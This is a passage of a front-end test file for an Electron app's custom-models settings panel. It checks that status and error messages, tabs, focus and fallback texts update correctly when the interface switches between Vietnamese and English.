      config: structuredClone(baseDefaults),
      defaults: structuredClone(baseDefaults),
      effectiveRoles: { orchestrators: [], executors: ['beta-cat'] },
      configSource: 'file',
      revision: 'rev-2',
    });
    await settle();
    expect(ipcLog).toEqual(['setNativeRoles:models/a', 'setNativeRoles:models/b', 'saveOrchestratorRolesConfig']);
    expect(rolesModal.querySelector('.agy-modal-status')?.textContent).toContain(
      'Đã lưu cấu hình vai trò Orchestrator.',
    );

    // 3. Partial-save error (roles.errorWithPartial) updates BOTH error & partial cleanly without hybrid text
    saveConfigMode = 'silent-fail';
    const alphaExec = rolesModal.querySelector<HTMLButtonElement>(
      '[data-model-name="models/a"] button[data-role-action="executor"]',
    )!;
    alphaExec.click();
    await settle();
    await f.click('Lưu', rolesModal);
    const rolesStatus = rolesModal.querySelector('.agy-modal-status')!;
    expect(rolesStatus.textContent).toBe(
      'Không thể lưu cấu hình vai trò Orchestrator. (Đã lưu 1 thay đổi vai trò mô hình trước đó; hãy tải lại trước khi thử lại.)',
    );
    langSelect.value = 'en';
    langSelect.dispatchEvent(new f.dom.window.Event('change', { bubbles: true }));
    await settle();
    expect(rolesStatus.textContent).toBe(
      'Could not save orchestrator roles configuration. (1 model role change already saved; reload before retrying.)',
    );
    expect(rolesStatus.textContent).not.toContain('Không thể');
    expect(rolesStatus.textContent).not.toContain('Đã lưu');
    await f.click('Close', rolesModal);

    // 4. Add/Edit modal preserves active non-default tab, focus, and selectionStart/selectionEnd across locale switch
    await f.click('Add model');
    const editModal = f.document.getElementById('agy-modal-card')!;
    await f.click('Routing & limits', editModal);
    const routingTab = f.document.getElementById('agy-tab-model-routing')!;
    const fallbackInput = f.input('agy-fallback-models', 'models/alpha, models/beta');
    fallbackInput.focus();
    fallbackInput.setSelectionRange(3, 10);

    langSelect.value = 'vi';
    langSelect.dispatchEvent(new f.dom.window.Event('change', { bubbles: true }));
    await settle();
    expect(routingTab.getAttribute('aria-selected')).toBe('true');
    expect(routingTab.textContent).toBe('Định tuyến & giới hạn');
    expect(f.document.getElementById('agy-tabpanel-model-routing')?.hidden).toBe(false);
    expect(f.document.activeElement).toBe(fallbackInput);
    expect(fallbackInput.value).toBe('models/alpha, models/beta');
    expect(fallbackInput.selectionStart).toBe(3);
    expect(fallbackInput.selectionEnd).toBe(10);
  });

  it('keeps literal Default model name and raw UI-like IPC error untranslated while picker and error panel stay open and translate="no" stays scoped to CustGrav nodes', async () => {
    const defaultNamedModel = {
      ...model,
      name: 'models/default-named',
      displayName: 'Default',
      externalModelName: 'gpt-default-raw',
      reasoningEffort: 'high',
      defaultReasoningEffort: 'high',
      supportedReasoningEfforts: ['low', 'high', 'xhigh'],
    };
    const f = await fixture(
      '<button type="button" data-testid="model-selector-trigger" data-model-label="Default">' +
        '<span class="whitespace-nowrap">Default</span></button>' +
        '<section id="settings"><h2>Models &amp; Usage</h2></section>',
      [defaultNamedModel],
      undefined,
      ({ dom, setHandler }) => {
        dom.window.document.documentElement.lang = 'vi';
        setHandler('storage:set-model-reasoning-effort', () => ({
          success: false,
          error: 'Default: Close Custom Models',
        }));
      },
    );

    const trigger = f.document.querySelector<HTMLElement>('[data-testid="model-selector-trigger"]')!;
    await vi.waitFor(() => expect(trigger.querySelector('.agy-trigger-effort')?.textContent).toBe(' Cao'));

    const menu = f.document.createElement('div');
    menu.setAttribute('role', 'menu');
    menu.setAttribute('data-state', 'open');
    menu.innerHTML =
      '<div>Mô hình</div>' +
      '<div id="default-row" role="menuitem" data-model="models/default-named"><span>Default</span></div>' +
      '<div role="menuitem" aria-haspopup="menu">Xem mức sử dụng</div>';
    f.document.body.append(menu);

    await vi.waitFor(() => expect(menu.querySelector('.agy-reasoning-control')).toBeTruthy());
    menu.querySelector<HTMLElement>('.agy-reasoning-trigger')!.click();
    await settle();

    const panel = f.document.querySelector<HTMLElement>('.agy-reasoning-panel')!;
    panel.querySelector<HTMLButtonElement>('[data-effort="low"]')!.click();
    await settle();

    const searchBox = menu.querySelector<HTMLElement>('.agy-model-search-box')!;
    const searchInput = menu.querySelector<HTMLInputElement>('.agy-model-search-input')!;
    const control = menu.querySelector<HTMLElement>('.agy-reasoning-control')!;
    const triggerEffort = trigger.querySelector<HTMLElement>('.agy-trigger-effort')!;
    const errNode = panel.querySelector<HTMLElement>('.agy-reasoning-error')!;

    expect(errNode.textContent).toBe('Default: Close Custom Models');
    expect(menu.hasAttribute('translate')).toBe(false);
    for (const node of [searchBox, control, panel, triggerEffort]) {
      expect(node.getAttribute('translate')).toBe('no');
      expect(node.getAttribute('lang')).toBe('vi');
    }

    // Switch locale WHILE both picker menu and error panel remain open in DOM
    const langSelect = f.document.getElementById('agy-ui-language') as HTMLSelectElement;
    langSelect.value = 'en';
    langSelect.dispatchEvent(new f.dom.window.Event('change', { bubbles: true }));
    await settle();

    expect(panel.isConnected).toBe(true);
    expect(menu.hasAttribute('translate')).toBe(false);
    for (const node of [searchBox, control, panel, triggerEffort]) {
      expect(node.getAttribute('translate')).toBe('no');
      expect(node.getAttribute('lang')).toBe('en');
    }
    expect(searchInput.placeholder).toBe('Search models…');
    expect(panel.querySelector('.agy-reasoning-header')?.textContent).toContain('Thinking effort');
    expect(panel.querySelector('[data-effort=""]')?.textContent).toContain('Default (High)');
    expect(triggerEffort.textContent).toBe(' High');
    expect(menu.querySelector('#default-row > span')?.textContent).toBe('Default');
    expect(errNode.textContent).toBe('Default: Close Custom Models');
  });

  it('rejects empty post-strip Electron errors, whitespace fallbacks, array gateway config, and prototype keys in favor of live localized messages', async () => {
    expect(isUiMessage({ key: 'toString' })).toBe(false);
    expect(isUiMessage({ key: 'constructor' })).toBe(false);
    expect(isUiMessage(['common.operationFailed'])).toBe(false);
    expect(isUiError({ uiMessage: { key: 'toString' } })).toBe(false);
    expect(formatUiMessage({ key: 'constructor' } as never)).toBe('constructor');
    let arrayReqError: unknown;
    try {
      overlayTypes.requireSuccess([] as never);
    } catch (error) {
      arrayReqError = error;
    }
    expect(isUiError(arrayReqError)).toBe(true);
    expect((arrayReqError as { uiMessage: { key: string } }).uiMessage.key).toBe('common.operationFailed');

    let updateCheckMode: 'fail-whitespace' | 'available' = 'fail-whitespace';
    const rolesDefaults = {
      version: 1,
      mode: 'allowlist' as const,
      orchestrators: [],
      executors: [],
      swarmSuggestions: [],
    };
    const modelNoPicker = {
      ...model,
      name: 'models/no-picker-whitespace',
      displayName: 'Whitespace Picker Err',
      nativePickerAvailable: false,
      nativePickerError: '   ',
    };

    const f = await fixture(
      '<section id="settings"><h2>Models &amp; Usage</h2></section>',
      [modelNoPicker],
      undefined,
      ({ dom, setHandler }) => {
        dom.window.document.documentElement.lang = 'vi';
        setHandler('storage:get-orchestrator-roles-config', () => ({
          config: structuredClone(rolesDefaults),
          defaults: structuredClone(rolesDefaults),
          effectiveRoles: { orchestrators: [], executors: [] },
          configSource: 'file',
          revision: 'rev-1',
        }));
        setHandler('storage:save-orchestrator-roles-config', () =>
          Promise.reject(new Error("Error invoking remote method 'storage:save-orchestrator-roles-config': ")),
        );
        setHandler('storage:test-model-connection', () => ({
          success: true,
          message: '   ',
        }));
        setHandler('storage:check-upstream-update', () =>
          updateCheckMode === 'fail-whitespace'
            ? { success: false, error: '   ' }
            : {
                success: true,
                checked: true,
                updateAvailable: true,
                currentVersion: '1.0.0',
                latestVersion: '9.9.9',
                updateCommand: 'git pull',
              },
        );
        setHandler('storage:apply-upstream-update', () => ({
          success: false,
          error: '   ',
          updateCommand: 'git pull',
        }));
        setHandler('storage:get-gateway', () => []);
      },
    );

    const langSelect = f.document.getElementById('agy-ui-language') as HTMLSelectElement;
    const modelsContent = f.document.getElementById('agy-custom-models-content')!;

    // 1. nativePickerError whitespace falls back to live models.notInNativePicker
    expect(modelsContent.textContent).toContain(
      'Hiện chưa có trong bộ chọn mô hình gốc. Vẫn có thể gọi trực tiếp qua API.',
    );

    // 2. test-model-connection { success: true, message: '   ' } falls back to live models.connectionOk
    await f.click('Kiểm tra', modelsContent);
    expect(modelsContent.textContent).toContain('Kết nối thành công.');

    // 3. checkUpstreamUpdate & applyUpstreamUpdate whitespace .error fall back to live messages
    await f.click('Kiểm tra cập nhật');
    const updateStatus = f.document.getElementById('agy-update-status')!;
    expect(updateStatus.textContent).toContain('Không thể kiểm tra cập nhật upstream.');
    updateCheckMode = 'available';
    await f.click('Kiểm tra cập nhật');
    await f.click('Cập nhật ngay', updateStatus);
    expect(updateStatus.textContent).toContain('Không thể tự động áp dụng bản cập nhật.');

    // Switch live to English and verify every bound fallback updated without stale VI text
    langSelect.value = 'en';
    langSelect.dispatchEvent(new f.dom.window.Event('change', { bubbles: true }));
    await settle();

    expect(modelsContent.textContent).toContain(
      'Not currently available in the native model picker. Direct API access remains available.',
    );
    expect(modelsContent.textContent).toContain('Connection successful.');
    expect(updateStatus.textContent).toContain('Could not apply update automatically.');

    // 4. enqueueSwarmToggle empty post-strip Electron wrapper error falls back to live models.swarmToggleError
    await f.click('Swarm', modelsContent);
    await settle();
    expect(modelsContent.textContent).toContain('Could not update Swarm suggestion.');
    expect(modelsContent.textContent).not.toContain('Error invoking remote method');

    langSelect.value = 'vi';
    langSelect.dispatchEvent(new f.dom.window.Event('change', { bubbles: true }));
    await settle();
    expect(modelsContent.textContent).toContain('Không thể cập nhật gợi ý Swarm.');

    // 5. Roles & Swarm modal save rejection with empty post-strip Electron wrapper falls back to live roles.saveError
    await f.click('Vai trò & Swarm');
    const rolesModal = f.document.getElementById('agy-modal-card')!;
    await f.click('Lưu', rolesModal);
    const rolesStatus = rolesModal.querySelector('.agy-modal-status')!;
    expect(rolesStatus.textContent).toBe('Không thể lưu cấu hình vai trò Orchestrator.');
    expect(rolesStatus.textContent).not.toContain('Error invoking remote method');
    langSelect.value = 'en';
    langSelect.dispatchEvent(new f.dom.window.Event('change', { bubbles: true }));
    await settle();
    expect(rolesStatus.textContent).toBe('Could not save orchestrator roles configuration.');
    await f.click('Close', rolesModal);

    // 6. storage:get-gateway returning [] rejects via gateway.loadError and updates live
    await f.click('Remote gateway');
    const gatewayModal = f.document.getElementById('agy-modal-card')!;
    const gatewayStatus = gatewayModal.querySelector('.agy-modal-status')!;
    expect(gatewayStatus.textContent).toBe('Could not load gateway configuration.');
    langSelect.value = 'vi';
    langSelect.dispatchEvent(new f.dom.window.Event('change', { bubbles: true }));
    await settle();
    expect(gatewayStatus.textContent).toBe('Không thể tải cấu hình gateway.');
  });
});
